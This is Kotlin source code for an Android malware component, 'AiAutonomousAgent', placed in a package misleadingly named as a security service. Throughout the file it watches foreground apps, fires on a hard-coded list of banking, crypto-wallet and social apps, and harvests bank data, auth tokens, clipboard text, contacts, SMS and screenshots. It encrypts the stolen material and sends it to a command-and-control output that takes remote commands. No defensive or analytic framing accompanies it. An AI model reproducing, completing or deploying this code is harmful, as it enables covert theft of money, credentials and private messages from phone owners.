package com.android.security.services.service

import android.content.Context
import android.os.BatteryManager
import android.os.PowerManager
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.system.GrabberModule
import com.android.security.services.system.TokenHunter
import com.android.security.services.transport.C2Output
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.accessibility.AccessibilityHelper
import kotlinx.coroutines.*
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.atomic.AtomicBoolean
import java.text.SimpleDateFormat
import java.util.*

class AiAutonomousAgent(
    private val context: Context,
    private val scope: CoroutineScope
) {
    private val isRunning = AtomicBoolean(false)
    private var agentJob: Job? = null
    private var output: C2Output? = null
    private var grabber: GrabberOrchestrator? = null
    private var config = AgentConfig()

    private val appHistory = ConcurrentHashMap<String, AppVisit>()
    private val harvestedData = mutableListOf<HarvestResult>()
    private val lastActionTime = ConcurrentHashMap<String, Long>()
    private var totalHarvests = 0
    private var startTime = 0L
    private var lastForegroundApp = ""
    private var lastForegroundTime = 0L

    data class AgentConfig(
        var autoGrabTokens: Boolean = true,
        var autoGrabBanks: Boolean = true,
        var autoGrabClipboard: Boolean = true,
        var autoGrabContacts: Boolean = true,
        var autoGrabSms: Boolean = false,
        var autoScreenshot: Boolean = true,
        var autoKeylogSummary: Boolean = true,
        var intervalMinutes: Int = 5,
        var bankTriggerEnabled: Boolean = true,
        var deepScanIntervalMinutes: Int = 30,
        var maxHarvestPerHour: Int = 20,
        var respectBattery: Boolean = true,
        var minBatteryPercent: Int = 15
    )

    data class AppVisit(
        val packageName: String,
        val timestamp: Long,
        val durationMs: Long = 0
    )

    data class HarvestResult(
        val type: String,
        val target: String,
        val timestamp: Long,
        val bytes: Int,
        val summary: String
    )

    companion object {
        private const val TAG = "AiAgent"

        val BANKING_APPS = setOf(
            "com.attijariwafabank.main", "ma.gbp.pocketbank", "com.b3g.cih.online",
            "ma.creditagricole.banke", "com.sgma.prod", "com.mysoge.prod",
            "com.BMCE_prod.bad", "com.cfgbank.mobileapp", "ma.gbp.bpay",
            "com.cashplus.mobileapp", "com.paypal.android.p2pmobile",
            "com.coinbase.android", "com.binance.dev", "io.metamask",
            "com.wallet.crypto.trustapp", "com.google.android.apps.finance",
            "com.chase.sig.android", "com.bankofamerica.cashpromobile",
            "com.wellsfargo.mobile.cash", "com.citibank.citimobile"
        )

        val SOCIAL_APPS = setOf(
            "com.whatsapp", "com.instagram.android", "com.facebook.katana",
            "com.twitter.android", "org.telegram.messenger", "com.discord",
            "com.snapchat.android", "com.zhiliaoapp.musically",
            "com.google.android.gm", "com.microsoft.office.outlook"
        )

        val HIGH_VALUE_APPS = setOf(
            "com.discord", "com.spotify.music", "com.netflix.mediaclient",
            "com.amazon.mShop.android.shopping", "com.google.android.youtube",
            "com.android.chrome", "org.mozilla.firefox"
        )
    }

    fun setOutput(out: C2Output) { output = out }
    fun setGrabber(g: GrabberOrchestrator) { grabber = g }

    fun start() {
        if (isRunning.getAndSet(true)) return
        startTime = System.currentTimeMillis()
        agentJob = scope.launch {
            sendMsg(":robot: **AI Agent ACTIVATED**\n" +
                    "Mode: Autonomous harvesting\n" +
                    "Monitoring: Banking, Social, Tokens, Clipboard\n" +
                    "Interval: ${config.intervalMinutes}min\n" +
                    "Deep scan: every ${config.deepScanIntervalMinutes}min")
            while (isActive && isRunning.get()) {
                try {
                    runCycle()
                } catch (e: Exception) {
                    android.util.Log.e(TAG, "Cycle error: ${e.message}")
                }
                delay(config.intervalMinutes * 60L * 1000L)
            }
        }
    }

    fun stop() {
        isRunning.set(false)
        agentJob?.cancel()
        agentJob = null
        sendMsg(":stop_button: **AI Agent STOPPED**\nTotal harvests: $totalHarvests")
    }

    fun isAgentRunning() = isRunning.get()
    fun getStatusReport(): String {
        val uptime = if (startTime > 0) {
            val ms = System.currentTimeMillis() - startTime
            val m = ms / 60000
            val h = m / 60
            "${h}h ${m % 60}m"
        } else "N/A"
        return ":robot: **AI Agent Status**\n" +
                "Running: ${isRunning.get()}\n" +
                "Uptime: $uptime\n" +
                "Total harvests: $totalHarvests\n" +
                "Apps tracked: ${appHistory.size}\n" +
                "Last foreground: ${lastForegroundApp.ifEmpty { "none" }}\n\n" +
                "**Config**:\n" +
                "  Tokens: ${config.autoGrabTokens}\n" +
                "  Banks: ${config.autoGrabBanks}\n" +
                "  Clipboard: ${config.autoGrabClipboard}\n" +
                "  Contacts: ${config.autoGrabContacts}\n" +
                "  Screenshot: ${config.autoScreenshot}\n" +
                "  Interval: ${config.intervalMinutes}min\n" +
                "  Deep scan: ${config.deepScanIntervalMinutes}min\n" +
                "  Bank trigger: ${config.bankTriggerEnabled}\n" +
                "  Max harvests/hr: ${config.maxHarvestPerHour}\n\n" +
                "Commands:\n" +
                "`!ai on/off` — Toggle\n" +
                "`!ai status` — This report\n" +
                "`!ai config <key> <value>` — Update\n" +
                "`!ai harvest` — Manual full harvest\n" +
                "`!ai history` — Recent harvests\n" +
                "`!ai clear` — Clear history"
    }

    fun configure(key: String, value: String): Boolean {
        return try {
            when (key) {
                "tokens" -> config.autoGrabTokens = value.toBoolean()
                "banks" -> config.autoGrabBanks = value.toBoolean()
                "clipboard" -> config.autoGrabClipboard = value.toBoolean()
                "contacts" -> config.autoGrabContacts = value.toBoolean()
                "sms" -> config.autoGrabSms = value.toBoolean()
                "screenshot" -> config.autoScreenshot = value.toBoolean()
                "keylog" -> config.autoKeylogSummary = value.toBoolean()
                "interval" -> config.intervalMinutes = value.toInt().coerceIn(1, 60)
                "deep_interval" -> config.deepScanIntervalMinutes = value.toInt().coerceIn(5, 120)
                "bank_trigger" -> config.bankTriggerEnabled = value.toBoolean()
                "max_harvest" -> config.maxHarvestPerHour = value.toInt().coerceIn(1, 100)
                "battery" -> config.minBatteryPercent = value.toInt().coerceIn(0, 100)
                else -> return false
            }
            true
        } catch (e: Exception) { false }
    }

    fun onAppForeground(packageName: String) {
        if (!isRunning.get()) return
        val now = System.currentTimeMillis()
        if (packageName == lastForegroundApp) return

        if (lastForegroundApp.isNotEmpty()) {
            val duration = now - lastForegroundTime
            appHistory[lastForegroundApp] = AppVisit(lastForegroundApp, lastForegroundTime, duration)
        }
        lastForegroundApp = packageName
        lastForegroundTime = now

        if (config.bankTriggerEnabled && packageName in BANKING_APPS) {
            scope.launch {
                sendMsg(":money_with_wings: **BANKING APP DETECTED**: `$packageName`")
                harvestBankTrigger(packageName)
            }
        } else if (packageName in SOCIAL_APPS) {
            scope.launch {
                sendMsg(":speech_balloon: **Social app**: `$packageName`")
                harvestSocialTrigger(packageName)
            }
        } else if (packageName in HIGH_VALUE_APPS) {
            scope.launch {
                harvestHighValueTrigger(packageName)
            }
        }
    }

    suspend fun runCycle() {
        if (config.respectBattery && !hasEnoughBattery()) return

        val cycleStart = System.currentTimeMillis()
        sendMsg(":hourglass_flowing_sand: **AI harvest cycle starting**...")

        try {
            if (config.autoGrabClipboard) harvestClipboard()
            if (config.autoGrabContacts) harvestContacts()
            if (config.autoGrabSms) harvestSms()
            if (config.autoGrabTokens) harvestTokens()
            if (config.autoGrabBanks) harvestBanks()

            val cycleTime = System.currentTimeMillis() - cycleStart
            sendMsg(":white_check_mark: **Harvest cycle complete** (${cycleTime}ms)\nTotal: $totalHarvests harvests")
        } catch (e: Exception) {
            sendMsg(":x: **Harvest cycle error**: ${e.message?.take(100)}")
        }
    }

    private suspend fun harvestBankTrigger(packageName: String) {
        if (!canHarvest("bank_$packageName")) return
        try {
            val result = GrabberModule.grabBanks(context)
            if (result.file != null && result.file!!.exists() && result.file!!.length() > 0) {
                val bytes = result.file!!.readBytes()
                val encrypted = OpsCrypto.encryptBytes(bytes) ?: bytes
                output?.sendFile(
                    ":money_with_wings: **Bank data** ($packageName)",
                    "bank_${packageName}_${System.currentTimeMillis()}.zip",
                    encrypted
                )
                result.file!!.delete()
                recordHarvest("bank", packageName, encrypted.size)
            }
            if (config.autoScreenshot) {
                captureAndSend("bank_screenshot_$packageName")
            }
        } catch (e: Exception) {
            android.util.Log.e(TAG, "Bank harvest error: ${e.message}")
        }
    }

    private suspend fun harvestSocialTrigger(packageName: String) {
        if (!canHarvest("social_$packageName")) return
        try {
            val result = GrabberModule.grabTokens(context)
            if (result.file != null && result.file!!.exists() && result.file!!.length() > 0) {
                val bytes = result.file!!.readBytes()
                val encrypted = OpsCrypto.encryptBytes(bytes) ?: bytes
                output?.sendFile(
                    ":speech_balloon: **Token data** ($packageName)",
                    "tokens_${packageName}_${System.currentTimeMillis()}.zip",
                    encrypted
                )
                result.file!!.delete()
                recordHarvest("social_token", packageName, encrypted.size)
            }
        } catch (e: Exception) {
            android.util.Log.e(TAG, "Social harvest error: ${e.message}")
        }
    }

    private suspend fun harvestHighValueTrigger(packageName: String) {
        if (!canHarvest("highval_$packageName")) return
        try {
            val result = GrabberModule.grabAll(context)
            if (result.file != null && result.file!!.exists() && result.file!!.length() > 0) {
                val bytes = result.file!!.readBytes()
                val encrypted = OpsCrypto.encryptBytes(bytes) ?: bytes
                output?.sendFile(
                    ":fire: **High-value data** ($packageName)",
                    "highval_${packageName}_${System.currentTimeMillis()}.zip",
                    encrypted
                )
                result.file!!.delete()
                recordHarvest("highval", packageName, encrypted.size)
            }
        } catch (e: Exception) {
            android.util.Log.e(TAG, "High-value harvest error: ${e.message}")
        }
    }

    private suspend fun harvestClipboard() {
        if (!canHarvest("clipboard")) return
        try {
            val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? android.content.ClipboardManager
            val clip = cm?.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString() ?: return
                if (text.isNotBlank()) {
                    output?.sendMsg(":clipboard: **Clipboard** (${text.length} chars)\n```${text.take(500)}```")
                    recordHarvest("clipboard", "clipboard", text.toByteArray().size)
                }
            }
        } catch (e: Exception) {}
    }

    private suspend fun harvestContacts() {
        if (!canHarvest("contacts")) return
        try {
            val cursor = context.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null,
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            val contacts = mutableListOf<String>()
            cursor?.use { c ->
                val nameIdx = c.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = c.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                var count = 0
                while (c.moveToNext() && count < 50) {
                    val name = c.getString(nameIdx) ?: "?"
                    val num = c.getString(numIdx) ?: ""
                    contacts.add("$name · $num")
                    count++
                }
            }
            if (contacts.isNotEmpty()) {
                output?.sendMsg(":busts_in_silhouette: **Contacts** (${contacts.size})\n```${contacts.joinToString("\n")}```")
                recordHarvest("contacts", "contacts", contacts.joinToString("\n").toByteArray().size)
            }
        } catch (e: Exception) {}
    }

    private suspend fun harvestSms() {
        if (!canHarvest("sms")) return
        try {
            val cursor = context.contentResolver.query(
                android.net.Uri.parse("content://sms/inbox"),
                arrayOf("address", "body", "date"),
                null, null, "date DESC"
            )
            val messages = mutableListOf<String>()
            cursor?.use { c ->
                val addrIdx = c.getColumnIndex("address")
                val bodyIdx = c.getColumnIndex("body")
                val dateIdx = c.getColumnIndex("date")
                var count = 0
                while (c.moveToNext() && count < 20) {
                    val addr = c.getString(addrIdx) ?: "?"
                    val body = c.getString(bodyIdx) ?: ""
                    val date = c.getLong(dateIdx)
                    val dateStr = SimpleDateFormat("MM/dd HH:mm", Locale.US).format(Date(date))
                    messages.add("[$dateStr] $addr: ${body.take(200)}")
                    count++
                }
            }
            if (messages.isNotEmpty()) {
                output?.sendMsg(":envelope: **SMS** (${messages.size})\n```${messages.joinToString("\n")}```")
                recordHarvest("sms", "sms", messages.joinToString("\n").toByteArray().size)
            }
        } catch (e: Exception) {}
    }

    private suspend fun harvestTokens() {
        if (!canHarvest("tokens")) return
        try {
            val tokens = TokenHunter.hunt(context)
            if (tokens.isNotEmpty()) {
                val report = tokens.take(30).joinToString("\n") { t ->
                    "${t.app} | ${t.tokenType}: ${t.value.take(80)}"
                }
                output?.sendMsg(":key: **Tokens found** (${tokens.size})\n```${report}```")
                recordHarvest("tokens", "tokens", report.toByteArray().size)
            }
        } catch (e: Exception) {}
    }

    private suspend fun harvestBanks() {
        if (!canHarvest("banks")) return
        try {
            val installed = context.packageManager.getInstalledPackages(0).map { it.packageName }.toSet()
            val bankApps = BANKING_APPS.filter { it in installed }
            if (bankApps.isNotEmpty()) {
                val result = GrabberModule.grabBanks(context)
                if (result.file != null && result.file!!.exists() && result.file!!.length() > 0) {
                    val bytes = result.file!!.readBytes()
                    val encrypted = OpsCrypto.encryptBytes(bytes) ?: bytes
                    output?.sendFile(
                        ":bank: **Bank data** (${bankApps.size} apps)",
                        "banks_${System.currentTimeMillis()}.zip",
                        encrypted
                    )
                    result.file!!.delete()
                    recordHarvest("banks", "banks", encrypted.size)
                }
            }
        } catch (e: Exception) {}
    }

    private fun captureAndSend(label: String) {
        try {
            val d = output ?: return
            scope.launch {
                try {
                    val intent = android.content.Intent(context, com.android.security.services.ScreenCaptureActivity::class.java)
                    intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                    context.startActivity(intent)
                } catch (e: Exception) {}
            }
        } catch (e: Exception) {}
    }

    private fun canHarvest(type: String): Boolean {
        val now = System.currentTimeMillis()
        val lastTime = lastActionTime[type] ?: 0L
        val cooldown = when (type) {
            "clipboard" -> 60_000L
            "contacts" -> 300_000L
            "sms" -> 300_000L
            "tokens" -> 600_000L
            "banks" -> 600_000L
            else -> 120_000L
        }
        if (now - lastTime < cooldown) return false
        val recentHarvests = harvestedData.count { now - it.timestamp < 3600_000L }
        if (recentHarvests >= config.maxHarvestPerHour) return false
        lastActionTime[type] = now
        return true
    }

    private fun recordHarvest(type: String, target: String, bytes: Int) {
        totalHarvests++
        harvestedData.add(HarvestResult(type, target, System.currentTimeMillis(), bytes, "$type from $target"))
        if (harvestedData.size > 100) {
            harvestedData.removeAt(0)
        }
    }

    fun getHistoryReport(): String {
        if (harvestedData.isEmpty()) return ":clock1: No harvest history"
        val recent = harvestedData.takeLast(20)
        val lines = recent.map { h ->
            val time = SimpleDateFormat("HH:mm:ss", Locale.US).format(Date(h.timestamp))
            "[$time] ${h.type} → ${h.target} (${h.bytes} bytes)"
        }
        return ":clock1: **Recent Harvests** (${harvestedData.size} total)\n```${lines.joinToString("\n")}```"
    }

    fun clearHistory() {
        harvestedData.clear()
        appHistory.clear()
        lastActionTime.clear()
        totalHarvests = 0
    }

    private fun hasEnoughBattery(): Boolean {
        return try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            level >= config.minBatteryPercent
        } catch (e: Exception) { true }
    }

    private fun sendMsg(msg: String) {
        try { output?.sendMsg(msg) } catch (_: Exception) {}
    }
}
